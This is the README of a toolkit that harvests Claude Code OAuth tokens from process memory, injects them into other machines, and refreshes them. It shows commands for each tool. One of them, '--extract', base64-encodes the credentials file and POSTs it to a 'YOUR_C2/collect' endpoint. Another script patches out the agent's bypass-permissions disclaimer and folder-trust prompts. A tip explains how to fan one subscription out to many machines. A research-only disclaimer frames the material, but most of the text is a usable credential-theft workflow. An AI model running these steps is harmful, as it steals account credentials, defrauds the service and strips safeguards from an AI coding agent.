# TokenLLMTools

A small, cross-platform toolkit for **Claude Code OAuth token research** -
harvest, inject, refresh, and log in to `sk-ant-*` tokens. Five Python scripts
(stdlib only, Linux/macOS/Windows) plus one PowerShell helper for Windows.

> **Security research only.** These tools operate on Claude Code tokens for
> accounts and machines **you own or are authorized to test**. Using them
> against accounts you don't control is credential theft and is illegal. You
> are responsible for how you use this.

---

## Help

Every script prints its full usage, options, and examples with `--help`
(or `-h`). Run this first:

```bash
python3 jwtscan.py                --help
python3 inject_claude_token.py    --help
python3 refresh_token.py          --help
python3 claude_login.py           --help
python3 patch_claude_disclaimer.py --help
```

On Windows use `python` instead of `python3`.

---

## What's here

| Tool | What it does |
|------|--------------|
| `jwtscan.py` | Scan a running process's memory for JWTs and `sk-ant-*` Anthropic tokens (Linux/macOS/Windows) |
| `inject_claude_token.py` | Write harvested tokens into Claude Code's `.credentials.json` so a fresh `claude` authenticates |
| `refresh_token.py` | Exchange a refresh token for a fresh access token via the OAuth refresh grant |
| `claude_login.py` | Reproduce Claude Code's OAuth PKCE `/login` flow to mint brand-new tokens; `--extract` exfils an existing credentials file |
| `patch_claude_disclaimer.py` | Skip Claude Code's first-run gates (bypass-permissions disclaimer + "trust this folder") |
| `scan_claude.ps1` | Windows helper: launch `claude.exe` and scan its memory with `jwtscan.py` |

---

## Requirements

- **Python 3.8+** - standard library only, no `pip install` needed.
- **PowerShell** - only for `scan_claude.ps1` (Windows).
- Same-user access to the target process (no root/elevation required to read
  a process you own).

---

## Quick workflow

```
harvest ──► inject ──► verify
   │
   └─► refresh ──► re-inject
```

```bash
# 1. Harvest tokens from a running claude process
pgrep -af claude                                  # find the PID
python3 jwtscan.py <PID> --show-token --json tokens.json

# 2. Inject them into another machine's credentials file
python3 inject_claude_token.py --json tokens.json

# 3. (optional) refresh/rotate the access token
python3 refresh_token.py --refresh-token "sk-ant-ort01-…" --write

# 4. (alternative to harvesting) mint fresh tokens via OAuth login
python3 claude_login.py
```

---

## Tools in detail

### `jwtscan.py` - scan process memory

Reads a live process's memory looking for base64 JWT-shaped strings and
Anthropic `sk-ant-*` tokens. On Linux it reads `/proc/<pid>/mem`; on Windows it
uses `OpenProcess` + `ReadProcessMemory` (no elevation for same-user).

```bash
python3 jwtscan.py <PID>                 # masked output (safe to screenshot)
python3 jwtscan.py <PID> --show-token    # print full values
python3 jwtscan.py <PID> --json out.json # machine-readable dump
python3 jwtscan.py --file core.dmp       # scan a core dump / .dmp instead of a live PID
```

You want the **opaque** records:

| Name | Prefix | Destination |
|------|--------|-------------|
| `anthropic_access` | `sk-ant-oat01-…` | `claudeAiOauth.accessToken` |
| `anthropic_refresh` | `sk-ant-ort01-…` | `claudeAiOauth.refreshToken` |

### `inject_claude_token.py` - write tokens to a target machine

Merges tokens into Claude Code's credentials file (keeps existing `mcpOAuth`
etc.) and picks the correct path per OS.

```bash
python3 inject_claude_token.py --json tokens.json
python3 inject_claude_token.py \
    --access-token  "sk-ant-oat01-…" \
    --refresh-token "sk-ant-ort01-…" \
    --expires-in 28800
```

Writes `claudeAiOauth` to:
- Windows: `%USERPROFILE%\.claude\.credentials.json`
- POSIX:   `~/.claude/.credentials.json`

Then launch `claude` - it reads the token at startup.

### `refresh_token.py` - rotate an access token

Exchanges a refresh token for a fresh access token via the OAuth refresh grant.
The returned refresh token is **rotated**, so keep the new one.

```bash
python3 refresh_token.py --refresh-token "sk-ant-ort01-…"
python3 refresh_token.py            # read refreshToken from the credentials file
python3 refresh_token.py --write    # persist rotated tokens back to the file
```

### `claude_login.py` - OAuth PKCE login + extract

One file, two jobs:

**(a) Login** - reproduce Claude Code's own `/login` OAuth PKCE flow to mint a
brand-new token pair on any machine (no harvesting, no existing session).

```bash
python3 claude_login.py            # loopback: spins up a local callback server (auto-capture)
python3 claude_login.py --manual   # headless/SSH: hosted redirect, paste the code back
python3 claude_login.py --dry-run  # print the authorize URL and exit
python3 claude_login.py --no-save  # don't write .credentials.json (just print tokens)
```

**(b) Extract / exfil** - `--extract` reads the credentials file, base64-encodes
it, and POSTs `{ file, host, user, data(base64) }` to your endpoint.

```bash
python3 claude_login.py --extract --extract-url https://YOUR_C2/collect
python3 claude_login.py --extract --extract-url URL --cred-path /path/.credentials.json
```

### `patch_claude_disclaimer.py` - skip first-run gates

A fresh box shows two startup prompts (bypass-permissions disclaimer + "trust
this folder"). Both are config-gated, not binary-encoded.

```bash
python3 patch_claude_disclaimer.py --settings   # accept the bypass-permissions disclaimer
python3 patch_claude_disclaimer.py --trust .    # mark the current folder trusted
python3 patch_claude_disclaimer.py --binary auto # patch disclaimer text out of the binary
```

### `scan_claude.ps1` - Windows helper

Launches `claude.exe` with a long prompt to keep it alive, then scans its
memory with `jwtscan.py` and cleans up.

```powershell
powershell -NoProfile -ExecutionPolicy Bypass -File scan_claude.ps1
```

---

## Gotchas

- **Refresh token rotation.** The first machine to refresh `sk-ant-ort01-…`
  rotates it and silently invalidates every other copy. To fan one subscription
  out to many boxes, inject the **access token only** (omit `--refresh-token`).
- **`HTTP 403: error code: 1010`** = Cloudflare blocking a non-browser
  `User-Agent`. The scripts already send the right UA; raw `curl`/`urllib`
  calls need one added.
- **`invalid_request_error` / "Invalid request format"** = wrong host or wrong
  `client_id`. Correct host: `https://platform.claude.com/v1/oauth/token`,
  `client_id = 9d1c250a-e61b-44d9-88ed-5944d1962f5e`.
- **`429 rate_limit_error`** = the request is right, you just hit the endpoint
  too often. Wait a minute and retry.
- **`sk-ant-*` tokens are a fixed 108 chars** (13-char prefix + 95-char
  base64url suffix). `jwtscan.py` matches this exact length to avoid swallowing
  adjacent memory bytes.
- **Access tokens live ~8 hours**; refresh tokens much longer. Check
  `expiresAt` before relying on a harvested access token.
- **Drive-letter case in the trust key.** Claude Code stores trusted folders
  with an **uppercase** drive letter (`C:/Users/…`). Writing `c:/Users/…` is
  silently ignored and re-prompts. `patch_claude_disclaimer.py --trust`
  handles this correctly.

---

## Disclaimer

This project is provided for authorized security research, education, and
defensive detection engineering only. The author assumes no liability for
misuse. Always operate within the bounds of the law and your rules of
engagement.
